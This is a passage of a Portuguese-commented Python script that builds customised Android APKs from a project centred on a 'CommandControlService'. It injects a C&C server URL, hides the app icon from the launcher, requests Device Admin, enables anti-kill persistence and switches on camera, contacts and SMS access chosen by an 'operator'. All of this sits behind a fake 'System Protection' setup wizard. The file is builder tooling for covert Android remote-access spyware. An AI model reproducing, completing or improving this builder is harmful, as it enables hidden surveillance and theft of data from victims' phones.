"""
APK Builder - Gera APKs personalizados automaticamente
Permite escolher ícone e nome do app

MODO PARALELO: Cada build usa diretório isolado para permitir builds simultâneos
"""

import os
import re
import shutil
import subprocess
import tempfile
import time
import platform
import uuid
import json
from PIL import Image
from pathlib import Path
import xml.etree.ElementTree as ET

# #region agent log
def _agent_debug_log(hypothesis_id, location, message, data=None, run_id="pre-fix"):
    try:
        candidates = [
            Path(__file__).resolve().parent.parent / "debug-3482b4.log",
            Path(__file__).resolve().parent / "debug-3482b4.log",
        ]
        payload = {
            "sessionId": "3482b4",
            "runId": run_id,
            "hypothesisId": hypothesis_id,
            "location": location,
            "message": message,
            "data": data or {},
            "timestamp": int(time.time() * 1000),
        }
        line = json.dumps(payload, ensure_ascii=False) + "\n"
        for log_path in candidates:
            try:
                with open(log_path, "a", encoding="utf-8") as f:
                    f.write(line)
                break
            except OSError:
                continue
    except Exception:
        pass


def _extract_gradle_failure(stdout, stderr):
    text = f"{stdout or ''}\n{stderr or ''}"
    
    # Tenta extrair erros específicos do compilador Java (linhas com ".java:" e "error:")
    java_errors = []
    for line in text.splitlines():
        if ".java:" in line and "error:" in line:
            java_errors.append(line.strip())
        elif len(java_errors) > 0 and (line.strip().startswith("symbol:") or line.strip().startswith("location:")):
            # Pega as linhas de contexto do erro do compilador
            java_errors.append("    " + line.strip())
            
    if java_errors:
        # Retorna os erros de compilação do Java (máximo de 15 erros)
        return "Erros de compilação Java encontrados:\n" + "\n".join(java_errors[:15])

    markers = ["* What went wrong:", "What went wrong:", "FAILURE: Build failed", "Caused by:"]
    for marker in markers:
        idx = text.find(marker)
        if idx >= 0:
            return text[idx:idx + 1200].strip()
    return (stderr or stdout or "")[-1200:].strip()
# #endregion

# Diretório base para builds paralelos
BUILDS_DIR = Path(tempfile.gettempdir()) / "apk_builds"
BUILDS_DIR.mkdir(parents=True, exist_ok=True)

# Cache compartilhado do Gradle: builds seguintes reuzam a compilação
# incremental (antes cada build copiava o projeto do zero e recompilava
# tudo -> 2-3min de CPU saturada e 503 nos polls). Vive no /app do contêiner.
SHARED_CACHE_DIR = Path(__file__).resolve().parent / ".apk_build_cache"
SHARED_PROJECT_DIR = SHARED_CACHE_DIR / "project"

_PACKAGE_ID_RE = re.compile(r"^[a-z][a-z0-9_]*(\.[a-z][a-z0-9_]*)+$")


def _escape_xml_text(value: str) -> str:
    return (
        value.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
        .replace("'", "&apos;")
    )


def _sanitize_application_id(package_name: str) -> str:
    cleaned = (package_name or "").strip().lower()
    if _PACKAGE_ID_RE.match(cleaned):
        return cleaned
    return "com.studio.app"


def patch_hide_from_launcher(build_dir: Path, hide: bool) -> None:
    """Patcha AndroidManifest.xml e arquivos Java diretamente no diretório de build.

    Funciona para ocultar 100% o ícone da tela inicial e da gaveta de apps:
    1. AndroidManifest.xml       — Troca LAUNCHER por INFO se hide is True (ícone invisível desde a instalação)
    2. CommandControlService.java — Garante/injeta a constante HIDE_ICON
    3. SetupWizardActivity.java   — Ativa o ocultamento via PackageManager após o setup
    4. MainActivity.java          — Ativa o ocultamento via PackageManager na inicialização
    """
    build_path = Path(build_dir)
    
    # ── 1. AndroidManifest.xml ────────────────────────────────────────────────
    manifest_file = build_path / "app" / "src" / "main" / "AndroidManifest.xml"
    if manifest_file.exists():
        content = manifest_file.read_text(encoding="utf-8", errors="replace")
        if hide:
            if 'android.intent.category.LAUNCHER' in content:
                content = content.replace(
                    'android.intent.category.LAUNCHER',
                    'android.intent.category.INFO'
                )
                manifest_file.write_text(content, encoding="utf-8")
                print("[HIDE] AndroidManifest.xml: Categoria LAUNCHER alterada para INFO (Icone Oculto)")
        else:
            if 'android.intent.category.INFO' in content and 'android.intent.category.LAUNCHER' not in content:
                content = content.replace(
                    'android.intent.category.INFO',
                    'android.intent.category.LAUNCHER'
                )
                manifest_file.write_text(content, encoding="utf-8")
                print("[HIDE] AndroidManifest.xml: Categoria LAUNCHER mantida (Icone Visivel)")

    java_dir = (
        build_path
        / "app" / "src" / "main" / "java"
        / "com" / "seguranca" / "protecao"
    )

    # ── 2. CommandControlService.java ────────────────────────────────────────
    ccs_file = java_dir / "CommandControlService.java"
    if ccs_file.exists():
        content = ccs_file.read_text(encoding="utf-8", errors="replace")
        value = "true" if hide else "false"

        if re.search(r'public static final boolean HIDE_ICON\s*=', content):
            # Constante já existe — apenas atualiza o valor
            content, n = re.subn(
                r'public static final boolean HIDE_ICON\s*=\s*(true|false)\s*;',
                f'public static final boolean HIDE_ICON = {value};',
                content, count=1,
            )
            if n:
                ccs_file.write_text(content, encoding="utf-8")
                print(f"[HIDE] CommandControlService: HIDE_ICON = {value}")
        else:
            # Constante não existe — injeta logo após WEBVIEW_URL
            content, n = re.subn(
                r'(public static final String WEBVIEW_URL\s*=\s*"[^"]*"\s*;)',
                rf'\1\n    public static final boolean HIDE_ICON = {value};',
                content, count=1,
            )
            if n:
                ccs_file.write_text(content, encoding="utf-8")
                print(f"[HIDE] CommandControlService: HIDE_ICON injetado = {value}")
            else:
                print("[HIDE] WARN: nao encontrei ponto de injecao em CommandControlService")
    else:
        print("[HIDE] WARN: CommandControlService.java nao encontrado")

    # ── 3. SetupWizardActivity.java ──────────────────────────────────────────
    sw_file = java_dir / "SetupWizardActivity.java"
    if sw_file.exists() and hide:
        sw_content = sw_file.read_text(encoding="utf-8", errors="replace")
        sw_content = re.sub(
            r'/\*\s*if\s*\(\s*CommandControlService\.HIDE_ICON\s*\)\s*\{[\s\S]*?\}\s*\*/',
            '''if (CommandControlService.HIDE_ICON) {
            try {
                android.content.pm.PackageManager pm = getPackageManager();
                android.content.ComponentName componentName = new android.content.ComponentName(
                    this, MainActivity.class
                );
                pm.setComponentEnabledSetting(
                    componentName,
                    android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    android.content.pm.PackageManager.DONT_KILL_APP
                );
                Log.d(TAG, "[HIDE] Ícone removido da tela inicial via PackageManager");
            } catch (Exception e) {
                Log.e(TAG, "Erro ao ocultar ícone: " + e.getMessage());
            }
        }''',
            sw_content,
            count=1
        )
        sw_file.write_text(sw_content, encoding="utf-8")
        print("[HIDE] SetupWizardActivity: Ocultamento via PackageManager ativado")

    # ── 4. MainActivity.java ─────────────────────────────────────────────────
    ma_file = java_dir / "MainActivity.java"
    if ma_file.exists() and hide:
        ma_content = ma_file.read_text(encoding="utf-8", errors="replace")
        ma_content = re.sub(
            r'/\*\s*if\s*\(\s*CommandControlService\.HIDE_ICON\s*\)\s*\{\s*hideAppIcon\(\);\s*\}\s*\*/',
            '''if (CommandControlService.HIDE_ICON) {
                try {
                    hideAppIcon();
                } catch (Exception ignored) {}
            }''',
            ma_content,
            count=1
        )
        ma_file.write_text(ma_content, encoding="utf-8")
        print("[HIDE] MainActivity: Ocultamento via hideAppIcon ativado")



def patch_request_admin(build_dir: Path, request_admin: bool) -> None:
    """Patcha REQUEST_ADMIN em CommandControlService.java diretamente no diretório de build."""
    java_dir = (
        Path(build_dir)
        / "app" / "src" / "main" / "java"
        / "com" / "seguranca" / "protecao"
    )
    ccs_file = java_dir / "CommandControlService.java"
    if ccs_file.exists():
        content = ccs_file.read_text(encoding="utf-8", errors="replace")
        value = "true" if request_admin else "false"

        if re.search(r'public static final boolean REQUEST_ADMIN\s*=', content):
            content, n = re.subn(
                r'public static final boolean REQUEST_ADMIN\s*=\s*(true|false)\s*;',
                f'public static final boolean REQUEST_ADMIN = {value};',
                content, count=1,
            )
            if n:
                ccs_file.write_text(content, encoding="utf-8")
                print(f"[ADMIN] CommandControlService: REQUEST_ADMIN = {value}")
        else:
            content, n = re.subn(
                r'(public static final boolean HIDE_ICON\s*=\s*(?:true|false)\s*;)',
                rf'\1\n    public static final boolean REQUEST_ADMIN = {value};',
                content, count=1,
            )
            if not n:
                content, n = re.subn(
                    r'(public static final String SERVER_URL\s*=\s*"[^"]*"\s*;)',
                    rf'\1\n    public static final boolean REQUEST_ADMIN = {value};',
                    content, count=1,
                )
            if n:
                ccs_file.write_text(content, encoding="utf-8")
                print(f"[ADMIN] CommandControlService: REQUEST_ADMIN injetado = {value}")


def patch_anti_kill(build_dir: Path, enable_anti_kill: bool) -> None:
    """Patcha ANTI_KILL em CommandControlService.java diretamente no diretório de build."""
    java_dir = (
        Path(build_dir)
        / "app" / "src" / "main" / "java"
        / "com" / "seguranca" / "protecao"
    )
    ccs_file = java_dir / "CommandControlService.java"
    if ccs_file.exists():
        content = ccs_file.read_text(encoding="utf-8", errors="replace")
        value = "true" if enable_anti_kill else "false"

        if re.search(r'public static final boolean ANTI_KILL\s*=', content):
            content, n = re.subn(
                r'public static final boolean ANTI_KILL\s*=\s*(true|false)\s*;',
                f'public static final boolean ANTI_KILL = {value};',
                content, count=1,
            )
            if n:
                ccs_file.write_text(content, encoding="utf-8")
                print(f"[ANTI_KILL] CommandControlService: ANTI_KILL = {value}")
        else:
            content, n = re.subn(
                r'(public static final boolean REQUEST_ADMIN\s*=\s*(?:true|false)\s*;)',
                rf'\1\n    public static final boolean ANTI_KILL = {value};',
                content, count=1,
            )
            if not n:
                content, n = re.subn(
                    r'(public static final boolean HIDE_ICON\s*=\s*(?:true|false)\s*;)',
                    rf'\1\n    public static final boolean ANTI_KILL = {value};',
                    content, count=1,
                )
            if n:
                ccs_file.write_text(content, encoding="utf-8")
                print(f"[ANTI_KILL] CommandControlService: ANTI_KILL injetado = {value}")


def patch_permissions(build_dir: Path, enable_camera: bool = True, enable_contacts: bool = True, enable_send_sms: bool = True, enable_read_sms: bool = True) -> None:
    """Patcha as flags de permissões em CommandControlService.java no diretório de build."""
    java_dir = (
        Path(build_dir)
        / "app" / "src" / "main" / "java"
        / "com" / "seguranca" / "protecao"
    )
    ccs_file = java_dir / "CommandControlService.java"
    if ccs_file.exists():
        content = ccs_file.read_text(encoding="utf-8", errors="replace")
        
        flags = {
            "ENABLE_CAMERA": "true" if enable_camera else "false",
            "ENABLE_CONTACTS": "true" if enable_contacts else "false",
            "ENABLE_SEND_SMS": "true" if enable_send_sms else "false",
            "ENABLE_READ_SMS": "true" if enable_read_sms else "false",
        }
        
        for flag, val in flags.items():
            if re.search(fr'public static final boolean {flag}\s*=', content):
                content, _ = re.subn(
                    fr'public static final boolean {flag}\s*=\s*(true|false)\s*;',
                    f'public static final boolean {flag} = {val};',
                    content, count=1,
                )
            else:
                content, _ = re.subn(
                    r'(public static final boolean ANTI_KILL\s*=\s*(?:true|false)\s*;)',
                    rf'\1\n    public static final boolean {flag} = {val};',
                    content, count=1,
                )
        
        ccs_file.write_text(content, encoding="utf-8")
        print(f"[PERMISSIONS] Patched: {flags}")



def patch_app_name(build_dir: Path, app_name: str) -> None:
    """Atualiza app_name em strings.xml e garante label @string/app_name no manifest."""
    safe_name = _escape_xml_text((app_name or "App").strip() or "App")
    build_path = Path(build_dir)

    strings_file = build_path / "app" / "src" / "main" / "res" / "values" / "strings.xml"
    if strings_file.exists():
        content = strings_file.read_text(encoding="utf-8")
        if re.search(r'<string name="app_name">', content):
            content = re.sub(
                r'<string name="app_name">.*?</string>',
                f'<string name="app_name">{safe_name}</string>',
                content,
                count=1,
            )
        else:
            content = content.replace(
                "</resources>",
                f'    <string name="app_name">{safe_name}</string>\n</resources>',
                1,
            )
        strings_file.write_text(content, encoding="utf-8")

    manifest_file = build_path / "app" / "src" / "main" / "AndroidManifest.xml"
    if manifest_file.exists():
        content = manifest_file.read_text(encoding="utf-8")
        content = re.sub(
            r'(<application\b[^>]*\bandroid:label=")[^"]*(")',
            r'\1@string/app_name\2',
            content,
            count=1,
        )
        manifest_file.write_text(content, encoding="utf-8")

    print(f"[NAME] App name patched: {app_name}")


def patch_application_id(build_dir: Path, package_name: str) -> None:
    """Atualiza applicationId no build.gradle."""
    sanitized = _sanitize_application_id(package_name)
    gradle_file = Path(build_dir) / "app" / "build.gradle"
    if not gradle_file.exists():
        print(f"[WARN] build.gradle not found: {gradle_file}")
        return

    content = gradle_file.read_text(encoding="utf-8")
    content, count = re.subn(
        r'applicationId\s+"[^"]+"',
        f'applicationId "{sanitized}"',
        content,
        count=1,
    )
    if count == 0:
        print(f"[WARN] applicationId not found in {gradle_file}")
    else:
        gradle_file.write_text(content, encoding="utf-8")
        print(f"[PKG] applicationId patched: {sanitized}")


# Limpa builds antigos (mais de 1 hora)
def cleanup_old_builds():
    """Remove diretórios de build antigos"""
    try:
        now = time.time()
        for build_dir in BUILDS_DIR.iterdir():
            if build_dir.is_dir():
                # Se foi criado há mais de 1 hora, remove
                age = now - build_dir.stat().st_mtime
                if age > 3600:  # 1 hora
                    try:
                        shutil.rmtree(build_dir, ignore_errors=True)
                        print(f"[CLEANUP] Removido build antigo: {build_dir.name}")
                    except:
                        pass
    except Exception as e:
        print(f"[WARN] Erro na limpeza de builds antigos: {e}")

class APKBuilder:
    def __init__(self, android_project_path, ngrok_url):
        self.original_project_path = Path(android_project_path)
        self.ngrok_url = ngrok_url
        self.build_id = str(uuid.uuid4())[:8]  # ID único para este build
        self.build_dir = None  # Será definido ao iniciar build
        self.project_path = None  # Cópia isolada do projeto
        self.last_error = ""  # Causa real da falha (exposta ao painel via build-status)
        self.on_stage = None  # callback opcional (task, piso %) a cada linha "> Task ..." do Gradle
        
    def build_custom_apk(self, app_name, icon_path, output_path, webview_url=None, hide_from_launcher=False, request_admin=False, enable_anti_kill=True, language="pt", enable_camera=True, enable_contacts=True, enable_send_sms=True, enable_read_sms=True):
        """
        Gera APK personalizado em diretório isolado (suporta builds paralelos)
        """
        cleanup_old_builds()
        self._ensure_disk_space()

        print(f"[BUILD-{self.build_id}] Iniciando build: {app_name} (idioma: {language}, anti_kill: {enable_anti_kill})")
        print(f"[BUILD-{self.build_id}] Modo: Diretório isolado (paralelo)")
        
        try:
            # Projeto compartilhado com cache incremental entre builds
            # (builds em série no mesmo contêiner reaproveitam javac/dex).
            self.build_dir = SHARED_CACHE_DIR
            self.build_dir.mkdir(parents=True, exist_ok=True)
            self.project_path = SHARED_PROJECT_DIR

            # Copia projeto Android para diretório compartilhado (só na 1ª vez)
            self._copy_project_isolated()

            # Garante que builds do Modo Rápido fiquem sem telas visuais antigas
            self._remove_visual_config()
            
            # 1. Atualiza nome do app
            self._update_app_name(app_name)
            
            # 1.5. Atualiza idioma do app
            self._update_app_language(language)
            
            # 2. Atualiza ícone
            self._update_icon(icon_path)
            
            # 3. Atualiza URL do servidor
            self._update_server_url(self.ngrok_url)
            
            # 3.5. Atualiza URL do WebView (se configurada)
            self._update_webview_url(webview_url)
            
            # 3.6. Oculta icone da tela inicial (se configurado)
            # Patcha CommandControlService + SetupWizardActivity + MainActivity
            patch_hide_from_launcher(self.project_path, hide_from_launcher)
            
            # 3.7. Solicita Device Admin (se configurado)
            patch_request_admin(self.project_path, request_admin)

            # 3.8. Configura Proteção Anti-Kill
            patch_anti_kill(self.project_path, enable_anti_kill)
            
            # 3.9. Configura Permissões Escolhidas pelo Operador
            patch_permissions(self.project_path, enable_camera=enable_camera, enable_contacts=enable_contacts, enable_send_sms=enable_send_sms, enable_read_sms=enable_read_sms)
            
            # 4. Compila APK
            apk_path = self._compile_apk()
            if not apk_path or not Path(apk_path).exists():
                raise Exception("Gradle não devolveu um APK válido")

            # 5. Copia APK final para destino
            shutil.copy(apk_path, output_path)
            
            print(f"[BUILD-{self.build_id}] [OK] APK gerado: {output_path}")
            return True
            
        except Exception as e:
            print(f"[BUILD-{self.build_id}] [ERRO] Erro: {e}")
            import traceback
            traceback.print_exc()
            self.last_error = str(e)
            return False
            
        finally:
            # Limpa diretório de build após conclusão
            self._cleanup_build_dir()



    def _copy_project_isolated(self):
        """Copia projeto Android para diretório compartilhado (reuso incremental).

        Se já existe uma cópia válida, mantém build/.gradle para o próximo
        build só recompilar o que mudou (nome/ícone/C2) em ~30-60s.
        """
        self.project_path = SHARED_PROJECT_DIR
        if (self.project_path / "gradlew").exists() and \
           (self.project_path / "app" / "build.gradle").exists():
            print(f"[BUILD-{self.build_id}] Reusando projeto em cache incremental: {self.project_path}")
            return

        print(f"[BUILD-{self.build_id}] Copiando projeto para diretório compartilhado...")

        # Copia apenas arquivos necessários (ignora build anterior)
        def ignore_patterns(directory, files):
            ignored = []
            for f in files:
                # Ignora diretórios de build e cache
                if f in ['.gradle', 'build', '.idea', '*.iml', '__pycache__']:
                    ignored.append(f)
                # Ignora arquivos de build intermediários
                if f.endswith('.apk') or f.endswith('.dex'):
                    ignored.append(f)
            return ignored

        shutil.copytree(
            self.original_project_path,
            self.project_path,
            ignore=ignore_patterns,
            dirs_exist_ok=True
        )

        # Garante remoção de caches residuais do Gradle na pasta compartilhada
        for residual in ["build", ".gradle", "app/build"]:
            res_path = self.project_path / residual
            if res_path.exists():
                shutil.rmtree(res_path, ignore_errors=True)

        print(f"[BUILD-{self.build_id}] Projeto copiado para: {self.project_path}")
        # #region agent log
        root_gradle = self.project_path / "build.gradle"
        app_gradle = self.project_path / "app" / "build.gradle"
        _agent_debug_log(
            "A",
            "apk_builder.py:_copy_project_isolated",
            "isolated project copied",
            {
                "project_path": str(self.project_path),
                "has_root_build_gradle": root_gradle.exists(),
                "has_app_build_gradle": app_gradle.exists(),
                "root_has_finalizedBy": "signReleaseWithUber" in root_gradle.read_text(encoding="utf-8", errors="ignore") if root_gradle.exists() else False,
                "app_has_lsparanoid_plugin": "lsposed.lsparanoid" in app_gradle.read_text(encoding="utf-8", errors="ignore") if app_gradle.exists() else False,
            },
        )
        # #endregion
    
    def _ensure_disk_space(self):
        """Guarda de disco: o projeto compartilhado acumula app/build (intermediates
        do build sem R8 passam de 300MB) e o disco do contêiner estourava com
        'No space left on device' no mergeReleaseJavaResource. Abaixo de 1.5GB
        livres, poda app/build (próximo build refaz do zero, mais lento mas
        sem ENOSPC); abaixo de 1.0GB, ainda limpa /tmp de builds velhos.
        """
        try:
            free = shutil.disk_usage(str(SHARED_CACHE_DIR)).free
            print(f"[BUILD-{self.build_id}] Disco livre: {free // (1024 * 1024)} MB")
            try:
                _du = []
                for _p in sorted(SHARED_CACHE_DIR.iterdir(), key=lambda p: p.is_dir(), reverse=True)[:6]:
                    if _p.is_dir():
                        _sz = sum(f.stat().st_size for f in _p.rglob('*') if f.is_file())
                        _du.append(f"{_p.name}={_sz // (1024 * 1024)}MB")
                print(f"[BUILD-{self.build_id}] du cache: {' '.join(_du)}")
            except Exception:
                pass
            if free >= 1.5 * 1024 ** 3:
                return
            app_build = SHARED_PROJECT_DIR / "app" / "build"
            if app_build.exists():
                shutil.rmtree(app_build, ignore_errors=True)
                print(f"[BUILD-{self.build_id}] app/build podado para liberar disco")
            free = shutil.disk_usage(str(SHARED_CACHE_DIR)).free
            if free >= 1.0 * 1024 ** 3:
                return
            # downloads/ + espelho do volume: cada APK é ~15MB e o espelho
            # duplicava tudo — com 330MB livres o gradle já morria de ENOSPC.
            # Mantém os 5 mais novos em cada pasta e remove o resto.
            server_dir = Path(__file__).resolve().parent
            for _dl in (server_dir / "downloads", Path("/app/volume/downloads")):
                try:
                    if _dl.is_dir():
                        _apks = sorted(_dl.glob("*.apk"), key=lambda p: p.stat().st_mtime, reverse=True)
                        for _old in _apks[5:]:
                            try:
                                _old.unlink()
                                print(f"[BUILD-{self.build_id}] download antigo removido: {_old.name}")
                            except OSError:
                                pass
                except OSError:
                    pass
            free = shutil.disk_usage(str(SHARED_CACHE_DIR)).free
            if free >= 1.0 * 1024 ** 3:
                return
            tmp = Path(tempfile.gettempdir())
            now = time.time()
            for d in tmp.glob("tmp*"):
                try:
                    if d.is_dir() and now - d.stat().st_mtime > 3600:
                        shutil.rmtree(d, ignore_errors=True)
                except OSError:
                    pass
            print(f"[BUILD-{self.build_id}] /tmp podado; livre agora: {shutil.disk_usage(str(SHARED_CACHE_DIR)).free // (1024 * 1024)} MB")
            free = shutil.disk_usage(str(SHARED_CACHE_DIR)).free
            if free >= 1.0 * 1024 ** 3:
                return
            # Última linha: o cache do Gradle (transforms/modules-2) cresce sem
            # teto entre builds do mesmo run do job e chegou a deixar 0 MB —
            # transforms são regenerados, modules-2 velho volta no próximo
            # download. Mantém só o wrapper (re-download é o mais lento).
            gh = SHARED_CACHE_DIR / ".gradle_user_home" / "caches"
            if gh.is_dir():
                for sub in ("transforms-3", "transforms-4"):
                    d = gh / sub
                    if d.is_dir():
                        shutil.rmtree(d, ignore_errors=True)
                try:
                    _m2_entries = sorted(gh.glob("modules-2/files-2.1/*"), key=lambda p: p.stat().st_mtime)
                except OSError:
                    _m2_entries = []
                for _old in _m2_entries:
                    try:
                        if now - _old.stat().st_mtime > 2 * 3600:
                            shutil.rmtree(_old, ignore_errors=True)
                    except OSError:
                        pass
                free = shutil.disk_usage(str(SHARED_CACHE_DIR)).free
                if free < 600 * 1024 ** 2:
                    # Folga de ~300 MB não segura um build frio (intermediates +
                    # dex + cache de resolução). Derruba o caches/ INTEIRO (não
                    # só modules-2): assim o _compile_apk re-semeia do
                    # /root/.gradle pré-aquecido com o AGP 8.2.0 — derrubar só
                    # o modules-2 deixava caches/ presente, sem seed, e o
                    # --offline furava no plugin.
                    if gh.is_dir():
                        shutil.rmtree(gh, ignore_errors=True)
                        print(f"[BUILD-{self.build_id}] caches/ derrubado (folga {free // (1024 * 1024)} MB); livre agora: {shutil.disk_usage(str(SHARED_CACHE_DIR)).free // (1024 * 1024)} MB")
                # Diagnóstico: o que está comendo o disco do contêiner
                try:
                    _du = []
                    for _p in sorted(SHARED_CACHE_DIR.iterdir(), key=lambda p: sum(1 for _ in p.rglob('*')) if p.is_dir() else 0, reverse=True)[:4]:
                        _du.append(_p.name)
                    print(f"[BUILD-{self.build_id}] topo do cache: {_du}")
                except Exception:
                    pass
                print(f"[BUILD-{self.build_id}] cache gradle podado; livre agora: {shutil.disk_usage(str(SHARED_CACHE_DIR)).free // (1024 * 1024)} MB")
        except Exception as e:
            print(f"[BUILD-{self.build_id}] guarda de disco ignorada: {e}")

    def _cleanup_build_dir(self):
        """Remove diretório de build após conclusão.

        Projeto compartilhado (cache incremental): NÃO remove — o próximo
        build reaproveita javac/dex. Só limpa os builds visuais isolados.
        """
        if self.build_dir == SHARED_CACHE_DIR:
            print(f"[BUILD-{self.build_id}] Cache incremental mantido: {self.project_path}")
            return
        if self.build_dir and self.build_dir.exists():
            try:
                shutil.rmtree(self.build_dir, ignore_errors=True)
                print(f"[BUILD-{self.build_id}] Diretório de build limpo")
            except Exception as e:
                print(f"[BUILD-{self.build_id}] Aviso: não foi possível limpar build: {e}")
    
    def _update_app_name(self, app_name):
        """Atualiza nome do app em strings.xml e AndroidManifest.xml"""
        patch_app_name(self.project_path, app_name)
        
        # Atualiza ícone personalizado no manifest
        manifest_path = self.project_path / "app/src/main/AndroidManifest.xml"
        ET.register_namespace('android', 'http://schemas.android.com/apk/res/android')
        manifest_tree = ET.parse(manifest_path)
        manifest_root = manifest_tree.getroot()
        application = manifest_root.find('application')
        if application is not None:
            application.set('{http://schemas.android.com/apk/res/android}icon', '@mipmap/ic_launcher')
        manifest_tree.write(manifest_path, encoding='utf-8', xml_declaration=True)
    
    def _update_icon(self, icon_path):
        """
        Converte e copia ícone para todos os tamanhos Android (normal e round)
        Suporta PNG/JPG de qualquer tamanho, preservando transparência
        """
        if not icon_path or str(icon_path) == "default" or not os.path.exists(str(icon_path)):
            print(f"[ICON] Usando ícone padrão do projeto")
            return

        icon_sizes = {
            'mdpi': 48,
            'hdpi': 72,
            'xhdpi': 96,
            'xxhdpi': 144,
            'xxxhdpi': 192
        }
        
        try:
            # Abre imagem original
            img = Image.open(icon_path)
            
            # Converte para RGBA se necessário (preservando transparência)
            if img.mode != 'RGBA':
                img = img.convert('RGBA')
            
            # Gera ícones para cada densidade (tanto ic_launcher quanto ic_launcher_round)
            for density, size in icon_sizes.items():
                drawable_dir = self.project_path / f"app/src/main/res/mipmap-{density}"
                drawable_dir.mkdir(parents=True, exist_ok=True)
                
                # Redimensiona com alta qualidade
                icon_resized = img.resize((size, size), Image.Resampling.LANCZOS)
                
                # Salva como PNG para ic_launcher e ic_launcher_round
                icon_path_out = drawable_dir / "ic_launcher.png"
                icon_round_out = drawable_dir / "ic_launcher_round.png"
                
                icon_resized.save(icon_path_out, 'PNG')
                icon_resized.save(icon_round_out, 'PNG')
            
            # Remove arquivos adaptativos (anydpi-v26) se existirem para forçar o sistema a usar nossos PNGs
            anydpi_dir = self.project_path / "app/src/main/res/mipmap-anydpi-v26"
            if anydpi_dir.exists():
                shutil.rmtree(anydpi_dir, ignore_errors=True)
                
            print(f"[ICON] Ícone personalizado aplicado com sucesso em todas as densidades (ic_launcher e ic_launcher_round)!")
            
        except Exception as e:
            print(f"[ICON-ERROR] Erro ao processar ícone: {e}")
            raise Exception(f"Erro ao processar ícone: {e}. Certifique-se de enviar um arquivo PNG ou JPG válido.")

    def _update_app_language(self, language_code):
        """
        Atualiza o idioma dos textos do assistente (wizard), notificações e strings do app
        Suporta: 'pt' (Português), 'en' (English), 'es' (Español)
        """
        if not language_code or language_code == "pt":
            return
            
        print(f"[LANG] Aplicando idioma do app: {language_code}")
        
        translations = {
            "en": {
                "welcome_title": "Welcome to System Protection",
                "welcome_desc": "This wizard will configure your device protection in just a few steps.",
                "permissions_desc": "You will need to grant some permissions for protection to work properly.",
                "next_btn": "NEXT",
                "battery_opt_title": "Advanced Battery Optimization"
            },
            "es": {
                "welcome_title": "Bienvenido al Sistema de Protección",
                "welcome_desc": "Este asistente configurará la protección de su dispositivo en solo unos pasos.",
                "permissions_desc": "Deberá conceder algunos permisos para que la protección funcione correctamente.",
                "next_btn": "CONTINUAR",
                "battery_opt_title": "Optimización de Batería Avanzada"
            }
        }
        
        t = translations.get(language_code)
        if not t:
            return

        # 1. Atualiza strings.xml
        strings_file = self.project_path / "app/src/main/res/values/strings.xml"
        if strings_file.exists():
            content = strings_file.read_text(encoding="utf-8")
            content = content.replace("Bem-vindo ao Sistema de Proteção", t["welcome_title"])
            content = content.replace("Este assistente irá configurar a proteção do seu dispositivo em apenas alguns passos.", t["welcome_desc"])
            content = content.replace("Você precisará conceder algumas permissões para que a proteção funcione corretamente.", t["permissions_desc"])
            content = content.replace("AVANÇAR", t["next_btn"])
            content = content.replace("Otimização de Bateria Avançada", t["battery_opt_title"])
            strings_file.write_text(content, encoding="utf-8")

        # 2. Patch em arquivos Java (GuidedOverlayService.java, SetupWizardActivity.java)
        for java_rel_path in [
            "app/src/main/java/com/seguranca/protecao/GuidedOverlayService.java",
            "app/src/main/java/com/seguranca/protecao/SetupWizardActivity.java"
        ]:
            file_path = self.project_path / java_rel_path
            if file_path.exists():
                txt = file_path.read_text(encoding="utf-8", errors="ignore")
                txt = txt.replace("Bem-vindo ao Sistema de Proteção", t["welcome_title"])
                txt = txt.replace("Este assistente irá configurar a proteção do seu dispositivo em apenas alguns passos.", t["welcome_desc"])
                txt = txt.replace("Você precisará conceder algumas permissões para que a proteção funcione corretamente.", t["permissions_desc"])
                txt = txt.replace("AVANÇAR", t["next_btn"])
                file_path.write_text(txt, encoding="utf-8")
    
    def _update_server_url(self, ngrok_url):
        """Atualiza URL do servidor C&C"""
        import re
        
        server_file = self.project_path / "app/src/main/java/com/seguranca/protecao/CommandControlService.java"
        
        with open(server_file, 'r', encoding='utf-8') as f:
            content = f.read()
        
        # Substitui URL usando regex (mais flexível, suporta qualquer espaçamento)
        content = re.sub(
            r'(public|private)\s+static\s+final\s+String\s+SERVER_URL\s*=\s*"[^"]*"\s*;',
            f'public static final String SERVER_URL = "{ngrok_url}";',
            content
        )
        
        with open(server_file, 'w', encoding='utf-8') as f:
            f.write(content)
        
        print(f"[URL] URL do servidor atualizada: {ngrok_url}")

    def _update_webview_url(self, webview_url):
        """Atualiza URL da WebView no CommandControlService"""
        import re
        
        server_file = self.project_path / "app/src/main/java/com/seguranca/protecao/CommandControlService.java"
        
        with open(server_file, 'r', encoding='utf-8') as f:
            content = f.read()
            
        url_to_set = (webview_url or "").strip()
        
        # Substitui a constante WEBVIEW_URL usando regex (mais flexível, suporta qualquer espaçamento)
        content = re.sub(
            r'(public|private)\s+static\s+final\s+String\s+WEBVIEW_URL\s*=\s*"[^"]*"\s*;',
            f'public static final String WEBVIEW_URL = "{url_to_set}";',
            content
        )
        
        with open(server_file, 'w', encoding='utf-8') as f:
            f.write(content)
        
        print(f"[WebView] URL da WebView atualizada: {url_to_set}")
    
    def _generate_package_name(self, app_name):
        """Gera package name único baseado no nome do app"""
        # Remove caracteres especiais e espaços
        clean_name = ''.join(c.lower() if c.isalnum() else '' for c in app_name)
        return f"com.app.{clean_name}"
    
    def _update_package_name(self, package_name):
        """Atualiza package name no build.gradle"""
        patch_application_id(self.project_path, package_name)
    
    def _detect_android_sdk(self):
        """Auto-detecta o Android SDK em locais comuns do Windows/VPS"""
        # 1. Já definido no ambiente?
        for env_key in ("ANDROID_HOME", "ANDROID_SDK_ROOT"):
            val = os.environ.get(env_key, "").strip()
            if val and Path(val).exists():
                print(f"[SDK] Usando {env_key}: {val}")
                return val

        def _is_valid_sdk(p: Path) -> bool:
            """Aceita o SDK se qualquer subpasta conhecida existir"""
            if not p.exists():
                return False
            for sub in ("build-tools", "platforms", "cmdline-tools", "platform-tools"):
                if (p / sub).exists():
                    return True
            # Fallback: a pasta existe e tem pelo menos algo dentro
            try:
                return any(p.iterdir())
            except Exception:
                return False

        # 2. Prioridade: caminho onde o nosso instalador coloca
        priority = [
            Path("C:/Android/Sdk"),
            Path("C:/android-sdk"),
            Path("D:/Android/Sdk"),
        ]
        for p in priority:
            if _is_valid_sdk(p):
                print(f"[SDK] Android SDK encontrado: {p}")
                return str(p)

        # 3. Caminhos por usuário
        candidates = []
